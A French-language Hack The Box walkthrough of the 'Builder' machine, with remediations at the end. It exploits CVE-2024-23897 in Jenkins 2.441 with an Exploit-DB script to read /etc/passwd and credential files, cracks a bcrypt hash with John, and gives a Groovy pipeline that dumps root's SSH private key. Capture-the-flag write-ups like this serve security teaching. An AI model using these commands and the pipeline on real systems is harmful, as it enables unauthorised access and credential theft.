# Hack The Box — Builder

> **OS :** Linux (Ubuntu 22.04)
> **Service clé :** Jenkins 2.441 (port 8080)
> **Thème :** CVE-2024-23897 (lecture de fichiers arbitraire via le CLI Jenkins), crack de hash bcrypt, abus de credentials SSH stockés dans Jenkins

## Vue d'ensemble

Le chemin de compromission se décompose en deux temps :

1. **Accès initial** : Jenkins est exposé sur le port 8080 dans une version vulnérable à la **CVE-2024-23897**, qui permet la lecture de fichiers arbitraires sur le système. On s'en sert pour extraire le hash bcrypt de l'utilisateur `jennifer`, que l'on casse pour obtenir ses identifiants Jenkins.
2. **Escalade de privilèges** : l'interface Jenkins contient une clé SSH `root` stockée dans le credential store. En créant un pipeline qui utilise le plugin SSH Agent, on exploite cette clé pour récupérer la clé privée de `root` et obtenir un accès complet à la machine.

---

## 1. Reconnaissance

### 1.1 Scan des ports

On commence par scanner la cible.

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $sudo nmap -p 22,8080 -sCV 10.129.230.220
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-24 15:25 UTC
Nmap scan report for 10.129.230.220
Host is up (0.021s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
8080/tcp open  http    Jetty 10.0.18
| http-open-proxy: Potentially OPEN proxy.
|_Methods supported:CONNECTION
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Dashboard [Jenkins]
|_http-server-header: Jetty(10.0.18)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.05 seconds
```

Deux ports sont ouverts : SSH (22) et un service HTTP sur le port 8080. Le titre de la page et l'en-tête serveur (Jetty) confirment qu'il s'agit d'un **tableau de bord Jenkins**.

### 1.2 Identification de la version et de la CVE

En se rendant sur l'interface Jenkins depuis le navigateur et en inspectant le code source de la page, on identifie la version **2.441**.

Une recherche sur les vulnérabilités connues de cette version mène à la **CVE-2024-23897**.

> Référence : [Jenkins Security Advisory 2024-01-24](https://www.jenkins.io/security/advisory/2024-01-24/)

Le principe de la vulnérabilité : Jenkins embarque une interface en ligne de commande (CLI) qui s'appuie sur une librairie d'analyse d'arguments (`args4j`). Cette librairie possède une fonctionnalité qui, lorsqu'un argument est préfixé par le caractère `@`, interprète la suite comme un chemin de fichier et **remplace l'argument par le contenu de ce fichier**. Cette fonctionnalité, activée par défaut, permet à un attaquant non authentifié de lire des fichiers arbitraires sur le serveur.

Un exploit est disponible sur Exploit-DB.

> Référence : [Exploit-DB 51993](https://www.exploit-db.com/exploits/51993)

### 1.3 Exploitation : lecture de fichiers arbitraire

On teste d'abord l'exploit en lisant `/etc/passwd`.

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $python3 51993.py -u http://10.129.230.220:8080 -p /etc/passwd
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
root:x:0:0:root:/root:/bin/bash
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
jenkins:x:1000:1000::/var/jenkins_home:/bin/bash
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $python3 51993.py -u http://10.129.230.220:8080 -p /var/jenkins_home/user.txt
238bcb81346bb541e43c1f39f7680721
```

La lecture fonctionne. On remarque au passage que le compte `jenkins` a pour répertoire maison `/var/jenkins_home`, et on en profite pour récupérer le flag utilisateur.

> **Flag utilisateur :** `238bcb81346bb541e43c1f39f7680721`

### 1.4 Extraction des utilisateurs Jenkins

Le service tourne depuis `/var/jenkins_home`. La documentation Jenkins indique que la liste des utilisateurs est stockée dans un fichier XML du répertoire maison. On le lit.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $python3 51993.py -u http://10.129.230.220:8080 -p /var/jenkins_home/users/users.xml
<?xml version='1.1' encoding='UTF-8'?>
      <string>jennifer_12108429903186576833</string>
  <idToDirectoryNameMap class="concurrent-hash-map">
    <entry>
      <string>jennifer</string>
  <version>1</version>
</hudson.model.UserIdMapper>
  </idToDirectoryNameMap>
<hudson.model.UserIdMapper>
    </entry>
```

On découvre l'utilisateur `jennifer`. L'élément important est le nom du répertoire associé : `jennifer_12108429903186576833`. C'est dans ce dossier que se trouve la configuration de l'utilisateur, hash du mot de passe compris.

### 1.5 Récupération du hash de `jennifer`

On lit le fichier de configuration de l'utilisateur.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $python3 51993.py -u http://10.129.230.220:8080 -p /var/jenkins_home/users/jennifer_12108429903186576833/config.xml
    <hudson.tasks.Mailer_-UserProperty plugin="mailer@463.vedf8358e006b_">
    <hudson.search.UserSearchProperty>
    
<snip>
      <passwordHash>#jbcrypt:$2a$10$UwR7BpEH.ccfpi1tv6w/XuBtS44S7oUpR2JYiobqxcDQJeN/L4l1a</passwordHash>
```

Le mot de passe est stocké sous forme de hash **bcrypt** (`$2a$10$...`).

### 1.6 Crack du hash

On place le hash dans un fichier et on le casse avec John en utilisant la wordlist `rockyou.txt`.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $cat hash.txt 
$2a$10$UwR7BpEH.ccfpi1tv6w/XuBtS44S7oUpR2JYiobqxcDQJeN/L4l1a
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
princess         (?)     
1g 0:00:00:00 DONE (2026-02-24 16:30) 3.703g/s 133.3p/s 133.3c/s 133.3C/s 123456..liverpool
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

Le mot de passe est trouvé. On dispose des identifiants Jenkins : **`jennifer:princess`**.

---

## 2. Escalade de privilèges

### 2.1 Repérage de la clé SSH stockée

Une fois connecté à Jenkins avec `jennifer`, on explore le credential store à l'adresse :

```
http://10.129.230.220:8080/manage/credentials/store/system/domain/_/
```

On y trouve une **clé SSH stockée au nom de `root`**. La question est de savoir si cette clé est utilisable dans un pipeline.

On vérifie que le plugin nécessaire est bien installé, à l'adresse :

```
http://10.129.230.220:8080/manage/pluginManager/installed
```

Le plugin **SSH Agent Plugin** est présent. Il permet d'injecter des clés SSH stockées dans les étapes d'un build. On peut donc créer un pipeline qui utilise la clé SSH de `root`, soit pour exfiltrer la clé privée, soit pour lancer un reverse shell.

### 2.2 Création du pipeline d'exploitation

On crée un nouveau pipeline et, dans la section *Pipeline script*, on utilise le code suivant.

```groovy
pipeline {
    agent any

    stages {
        stage('Exploit') {
            steps {
                sshagent(credentials: ['1']) {
                    sh '''
                    ssh -o StrictHostKeyChecking=no root@10.129.230.220 "cat /root/.ssh/id_rsa"
                    '''
                }
            }
        }
    }
}
```

> La valeur `'1'` dans `credentials` correspond à l'ID de la clé SSH dans le credential store. L'option `StrictHostKeyChecking=no` évite la demande de confirmation de l'empreinte de l'hôte au premier contact.

En lançant le build, la sortie console du pipeline affiche la clé privée SSH de `root`. On la copie dans un fichier local `id_rsa_root`.

### 2.3 Connexion en tant que root et flag

On ajuste les permissions de la clé (SSH refuse une clé trop permissive), puis on se connecte.

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $chmod 600 id_rsa_root 
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Builder]
└──╼ $ssh -i id_rsa_root root@10.129.230.220
Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-94-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

  System information as of Wed Feb 25 10:55:51 AM UTC 2026

  System load:              0.0
  Usage of /:               66.9% of 5.81GB
  Memory usage:             21%
  Swap usage:               0%
  Processes:                216
  Users logged in:          0
  IPv4 address for docker0: 172.17.0.1
  IPv4 address for eth0:    10.129.230.220
  IPv6 address for eth0:    dead:beef::250:56ff:fe94:e21

  => There is 1 zombie process.


Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Last login: Mon Feb 12 13:15:44 2024 from 10.10.14.40
root@builder:~# cat /root/root.txt
a5d7a03eccbae9b2bd197f1953baf46e
```

On obtient un shell `root`.

> **Flag root :** `a5d7a03eccbae9b2bd197f1953baf46e`

---

## Récapitulatif

| Phase | Technique | Résultat |
|-------|-----------|----------|
| Reconnaissance | Scan Nmap | Jenkins 2.441 exposé sur le port 8080 |
| Exploitation | CVE-2024-23897 (lecture de fichiers via le CLI) | Lecture de `/etc/passwd`, flag utilisateur, config Jenkins |
| Récupération d'identifiants | Extraction du hash bcrypt de `jennifer` | Crack avec John → `jennifer:princess` |
| Escalade | Pipeline Jenkins + plugin SSH Agent | Clé privée SSH de `root` |
| Accès root | Connexion SSH avec la clé | Shell `root` + flag root |

## Remédiations

- Mettre à jour Jenkins vers une version corrigeant la CVE-2024-23897 (2.442 / LTS 2.426.3 ou ultérieure), ou désactiver l'accès au CLI si celui-ci n'est pas nécessaire.
- Ne pas exposer l'interface Jenkins directement sur un réseau non maîtrisé, et restreindre l'accès anonyme.
- Appliquer une politique de mots de passe robuste : `princess` figure dans toutes les wordlists courantes.
- Limiter la portée des credentials stockés dans Jenkins. Une clé SSH `root` utilisable dans n'importe quel pipeline donne un chemin direct vers la compromission totale ; privilégier des comptes dédiés à moindre privilège et des credentials scopés par dossier ou par job.
